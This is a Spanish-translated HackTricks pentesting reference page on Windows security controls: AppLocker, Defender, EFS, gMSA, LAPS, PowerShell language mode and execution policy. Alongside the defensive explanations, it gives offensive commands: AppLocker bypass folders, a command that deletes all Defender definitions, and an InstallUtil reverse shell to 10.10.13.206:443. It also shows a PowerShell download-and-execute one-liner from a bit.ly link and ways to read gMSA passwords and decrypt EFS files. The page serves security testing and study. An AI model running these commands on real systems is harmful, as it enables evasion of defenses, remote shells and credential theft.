# <span class="translation-source-anchor" id="windows-security-controls"></span>Controles de seguridad de Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Política de AppLocker

Una lista blanca de aplicaciones es una lista de aplicaciones de software o ejecutables aprobados que pueden estar presentes y ejecutarse en un sistema. El objetivo es proteger el entorno frente a malware dañino y software no aprobado que no se ajusta a las necesidades empresariales específicas de una organización.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) es la **solución de listas blancas de aplicaciones** de Microsoft y proporciona a los administradores de sistemas control sobre **qué aplicaciones y archivos pueden ejecutar los usuarios**. Proporciona un **control granular** sobre ejecutables, scripts, archivos del instalador de Windows, DLL, aplicaciones empaquetadas e instaladores de aplicaciones empaquetadas.\
Es habitual que las organizaciones **bloqueen cmd.exe y PowerShell.exe** y el acceso de escritura a ciertos directorios, **pero todo esto se puede eludir**.

### <span class="translation-source-anchor" id="check"></span>Comprobación

Comprueba qué archivos/extensiones están en la lista negra/blanca:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` evalúa los archivos candidatos para una identidad específica con respecto a una directiva de AppLocker. Prueba la cuenta cuyo token ejecutará la carga útil, porque las reglas pueden aplicarse a usuarios o grupos; `Get-AppLockerFileInformation` también resulta útil para inspeccionar la ruta, el hash y los metadatos del editor con los que pueden coincidir las reglas.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Antes de considerar que un resultado de prueba denegado indica un bloqueo efectivo, inspecciona el **modo de aplicación efectivo de esa colección de reglas** y el servicio Identidad de aplicación. `AuditOnly` evalúa las reglas, pero permite la ejecución, mientras que `NotConfigured` no equivale a deshabilitado cuando esa colección contiene reglas.<sup>[[7]](#references)</sup> Un `AppIDSvc` detenido impide la aplicación de AppLocker.<sup>[[9]](#references)</sup> Estas comprobaciones permiten distinguir una elusión real de una directiva que nunca bloqueó el archivo.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Para una prueba de ejecución controlada, compara el registro de eventos de AppLocker: **8003/8006** indican que el EXE/DLL o el script/MSI se habría bloqueado en modo de auditoría; **8004/8007** indican que realmente se bloqueó. Prueba el mismo tipo de archivo y la misma identidad que la ruta de ejecución prevista.<sup>[[8]](#references)</sup>

Esta ruta del registro contiene las configuraciones y directivas aplicadas por AppLocker y permite revisar el conjunto actual de reglas aplicadas en el sistema:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Elusión

- **Carpetas con permisos de escritura** útiles para eludir la directiva de AppLocker: si AppLocker permite ejecutar cualquier elemento dentro de `C:\Windows\System32` o `C:\Windows`, hay **carpetas con permisos de escritura** que puedes usar para **eludirla**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Los binarios [**«LOLBAS»**](https://lolbas-project.github.io/) habitualmente **confiables** también pueden ser útiles para eludir AppLocker.
- **También es posible eludir las reglas mal redactadas**
  - Por ejemplo, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, puedes crear una **`allowed`, una carpeta llamada así** en cualquier lugar y se permitirá.
  - Las organizaciones también suelen centrarse en **bloquear el ejecutable `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, pero se olvidan de las **otras** [**ubicaciones de los ejecutables de PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), como `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` o `PowerShell_ISE.exe`.
- **La aplicación de reglas a DLL rara vez está habilitada** debido a la carga adicional que puede suponer para un sistema y a la cantidad de pruebas necesarias para garantizar que nada deje de funcionar. Por eso, usar **DLL como puertas traseras ayudará a eludir AppLocker**.
- Puedes usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **ejecutar código de PowerShell** en cualquier proceso y eludir AppLocker. Para obtener más información, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Almacenamiento de credenciales

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Administrador de cuentas de seguridad (SAM)

Las credenciales locales están en este archivo; las contraseñas están cifradas mediante hash.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autoridad de seguridad local (LSA): LSASS

Las **credenciales** (cifradas mediante hash) se **guardan** en la **memoria** de este subsistema para el inicio de sesión único.\
LSA **administra** la **directiva de seguridad** local (directiva de contraseñas, permisos de usuario...), la **autenticación**, los **tokens de acceso**...\
LSA será quien **compruebe** las credenciales proporcionadas en el archivo **SAM** (para un inicio de sesión local) y **se comunique** con el **controlador de dominio** para autenticar a un usuario del dominio.

Las **credenciales** se **guardan** en el **proceso LSASS**: tickets de Kerberos, hashes NT y LM y contraseñas que se pueden descifrar fácilmente.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Secretos de LSA

LSA puede guardar algunas credenciales en el disco:

- Contraseña de la cuenta de equipo de Active Directory (si no se puede acceder al controlador de dominio).
- Contraseñas de las cuentas de los servicios de Windows
- Contraseñas de las tareas programadas
- Otras (contraseña de aplicaciones IIS...)

### NTDS.dit

Es la base de datos de Active Directory. Solo está presente en los controladores de dominio.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) es un antivirus disponible en Windows 10 y Windows 11, y en algunas versiones de Windows Server. **Bloquea** herramientas habituales de pentesting, como **`WinPEAS`**. Sin embargo, hay formas de **eludir estas protecciones**.

### <span class="translation-source-anchor" id="check-1"></span>Comprobación

Para comprobar el **estado** de **Defender** , puedes ejecutar el cmdlet de PowerShell **`Get-MpComputerStatus`** (comprueba el valor de **`RealTimeProtectionEnabled`** para saber si está activo):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Para enumerarlo, también puedes ejecutar:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Sistema de archivos cifrados (EFS)

EFS protege los archivos mediante cifrado, utilizando una **clave simétrica** conocida como **clave de cifrado de archivos (FEK)**. Esta clave se cifra con la **clave pública** del usuario y se almacena en los metadatos `$EFS` de NTFS del archivo (`$LOGGED_UTILITY_STREAM`), **no** en un flujo de datos alternativo `$DATA` común.<sup>[[10]](#references)</sup> Cuando se necesita descifrar, la **clave privada** correspondiente del certificado digital del usuario descifra la FEK. Un agente de recuperación de datos (DRA) configurado tiene una copia cifrada independiente de la FEK en el campo de recuperación de datos.<sup>[[13]](#references)</sup>

Los **escenarios de descifrado sin intervención del usuario** incluyen:

- Cuando se mueven archivos o carpetas a un sistema de archivos que no es EFS, como [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), se descifran automáticamente.
- Los archivos cifrados que se envían por la red mediante el protocolo SMB/CIFS se descifran antes de la transmisión.

Este método de cifrado permite el **acceso transparente** del propietario a los archivos cifrados. Sin embargo, cambiar simplemente la contraseña del propietario e iniciar sesión no permitirá descifrarlos.

**Conclusiones clave**:

- EFS utiliza una FEK simétrica, cifrada con la clave pública del usuario.
- El descifrado utiliza la clave privada del usuario para acceder a la FEK.
- El descifrado automático se produce en condiciones específicas, como al copiar archivos a FAT32 o transmitirlos por la red.
- El propietario puede acceder a los archivos cifrados sin pasos adicionales.

### <span class="translation-source-anchor" id="check-efs-info"></span>Comprobar la información de EFS

No deduzcas que se usa EFS a partir de `%APPDATA%\Microsoft\Protect`: allí se almacenan claves maestras de DPAPI para muchas funciones de Windows.<sup>[[19]](#references)</sup> En su lugar, inspecciona un archivo cifrado con `cipher /c "C:\path\file"` para enumerar los certificados de usuario y recuperación. `cipher /e` y `cipher /d` cifran y descifran archivos para una entidad que tenga la clave privada correspondiente.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Descifrar archivos EFS

Si `cipher /c` muestra un certificado de recuperación y tienes su **clave privada DRA correspondiente** en un archivo PFX, importa ese archivo PFX en el almacén de certificados del usuario actual, y luego descifra el archivo.<sup>[[11]](#references)[[12]](#references)</sup> Un certificado DRA recién generado no puede descifrar archivos antiguos: su clave pública debe haberse incluido cuando se cifró el archivo. El acceso mediante ACL de NTFS o el mero restablecimiento de la contraseña de la cuenta no proporciona la clave privada necesaria.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Convertirse en la autoridad del sistema

Este método requiere que el **usuario víctima** esté **ejecutando** un **proceso** en el host. Si es así, desde una sesión de `meterpreter` puedes suplantar el token de proceso del usuario (`impersonate_token` desde `incognito`). Como alternativa, puedes `migrate` al proceso del usuario.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Conocer la contraseña del usuario

Mimikatz puede importar el certificado y la clave privada del usuario y, luego, usarlos para descifrar archivos protegidos con EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Cuentas de servicio administradas de grupo (gMSA)

Microsoft desarrolló las **cuentas de servicio administradas de grupo (gMSA)** para simplificar la administración de las cuentas de servicio en las infraestructuras de TI. A diferencia de las cuentas de servicio tradicionales, que suelen tener habilitada la opción «**La contraseña nunca expira**», las gMSA ofrecen una solución más segura y fácil de administrar:

- **Administración automática de contraseñas**: las gMSA usan una contraseña compleja de 240 bytes que normalmente cambia cada 30 días. Los controladores de dominio la derivan mediante material de clave de KDS, lo que elimina la necesidad de actualizar manualmente la contraseña.<sup>[[16]](#references)[[20]](#references)</sup>
- **Seguridad mejorada**: estas cuentas son inmunes a los bloqueos y no se pueden usar para iniciar sesión de forma interactiva, lo que aumenta su seguridad.
- **Compatibilidad con varios hosts**: las gMSA se pueden compartir entre varios hosts, por lo que son ideales para servicios que se ejecutan en varios servidores.
- **Compatibilidad con tareas programadas**: a diferencia de las cuentas de servicio administradas, las gMSA permiten ejecutar tareas programadas.
- **Administración simplificada de SPN**: el sistema actualiza automáticamente el Nombre principal de servicio (SPN) cuando se modifican los detalles sAMaccount o el nombre DNS del equipo, lo que simplifica la administración de SPN.

Un controlador de dominio construye el atributo LDAP _**msDS-ManagedPassword**_ al leerlo, a partir de material de contraseña derivado de KDS; el valor no es una contraseña almacenada de forma independiente. Normalmente cambia cada 30 días.<sup>[[20]](#references)</sup> El [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) devuelto **no es una contraseña cifrada**: su campo `CurrentPassword` contiene la contraseña en texto sin cifrar.<sup>[[14]](#references)</sup> El acceso se comprueba con `msDS-GroupMSAMembership`, por lo que cualquier entidad principal con permisos de recuperación está incluida, no solo los administradores o los hosts del servicio.<sup>[[15]](#references)</sup> La conexión LDAP debe proporcionar confidencialidad, por ejemplo, mediante LDAPS o el sellado SASL.<sup>[[20]](#references)</sup>

Para derivar contraseñas sin conexión tras la exposición de la clave raíz de KDS, consulta [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Puedes leer esta contraseña con [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Encuentra más información en esta publicación**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Además, consulta esta [página web](https://cube0x0.github.io/Relaying-for-gMSA/) sobre cómo realizar un **ataque de retransmisión NTLM** para **leer** la **contraseña** de **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Durante la enumeración, distingue entre el **LAPS heredado de Microsoft** y la implementación nativa de **Windows LAPS** . Windows LAPS se incluyó en las actualizaciones de Windows del 11 de abril de 2023 y puede realizar copias de seguridad de la contraseña de una cuenta de administrador local administrada en **Windows Server Active Directory** o **Microsoft Entra ID**. En las implementaciones respaldadas por AD, también puede cifrar contraseñas, conservar un historial de contraseñas cifradas y administrar la contraseña DSRM de un controlador de dominio. El MSI heredado descargable está obsoleto en las versiones más recientes de Windows, aunque Windows LAPS puede funcionar en modo de emulación heredada.<sup>[[6]](#references)</sup>

Como Microsoft LAPS heredado y Windows LAPS son implementaciones distintas, identifica cuál está implementada antes de aplicar ataques específicos de atributos o cmdlets. La página enlazada cubre la detección, la enumeración de ACL, la recuperación, la manipulación de la expiración y la recuperación sin conexión, sin duplicar aquí esos procedimientos.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Modo de lenguaje restringido de PS

PowerShell [**Modo de lenguaje restringido**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **restringe muchas de las funciones** necesarias para usar PowerShell de forma eficaz, como el bloqueo de objetos COM y la autorización exclusiva de tipos de .NET aprobados, flujos de trabajo basados en XAML, clases de PowerShell y mucho más.

### <span class="translation-source-anchor" id="check-2"></span>**Comprobar**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Elusión

`powershell.exe -Version 2` era una opción heredada para volver a una versión anterior, disponible únicamente en equipos con el motor opcional de PowerShell 2 instalado. Ya no se incluye en Windows 11 24H2 ni en Windows Server 2025 actualizados; no lo consideres una forma vigente de eludir CLM.<sup>[[17]](#references)</sup> Con el control de aplicaciones, PowerShell ejecuta el código no confiable en modo de lenguaje restringido, mientras que los scripts de confianza según la directiva pueden ejecutarse en modo de lenguaje completo.<sup>[[18]](#references)</sup>

En configuraciones anteriores, puedes usar [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Para compilarlo, quizá tengas que** **** _**Agregar una referencia**_ -> _Examinar_ ->_Examinar_ -> agregar `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` y **cambiar el proyecto a .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Elusión directa:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Puedes usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **ejecutar código de PowerShell** en cualquier proceso y eludir el modo restringido. Para obtener más información, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Directiva de ejecución de PS

De forma predeterminada, está establecida como **restringida.** Principales formas de eludir esta directiva:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Puedes encontrar más información [aquí](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfaz del proveedor de soporte de seguridad (SSPI)

Es la API que se puede usar para autenticar a los usuarios.

SSPI se encarga de encontrar el protocolo adecuado para dos equipos que quieren comunicarse. El método preferido para esto es Kerberos. A continuación, SSPI negociará qué protocolo de autenticación se utilizará; estos protocolos de autenticación se denominan proveedores de soporte de seguridad (SSP), se encuentran en cada equipo Windows en forma de DLL, y ambos equipos deben admitir el mismo protocolo para poder comunicarse.

### <span class="translation-source-anchor" id="main-ssps"></span>Principales SSP

- **Kerberos**: el preferido
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** y **NTLMv2**: por motivos de compatibilidad
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: servidores web y LDAP; contraseña en forma de hash MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL y TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: se usa para negociar el protocolo que se utilizará (Kerberos o NTLM; Kerberos es el predeterminado)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>La negociación puede ofrecer varios métodos o solo uno.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC: Control de cuentas de usuario

[El Control de cuentas de usuario (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) es una función que permite mostrar una **solicitud de consentimiento para actividades con privilegios elevados**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Omitir AppLocker y el modo de lenguaje restringido de PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Guía: descifrar archivos EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Retransmisión para gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 formas de omitir la directiva de ejecución de PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Usar los cmdlets de Windows PowerShell de AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Introducción a Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Trabajar con reglas de AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Usar el Visor de eventos con AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Procesos e interacciones de AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Flujos de archivos (sistemas de archivos locales)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Comando Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Comando Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Hacer una copia de seguridad de la clave privada EFS del agente de recuperación](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Atributo ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Cuentas de servicio administradas de grupo seguras](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Características quitadas de Windows para clientes](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Usar App Control para proteger PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Evento 4693 y claves maestras de DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Construcción de msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
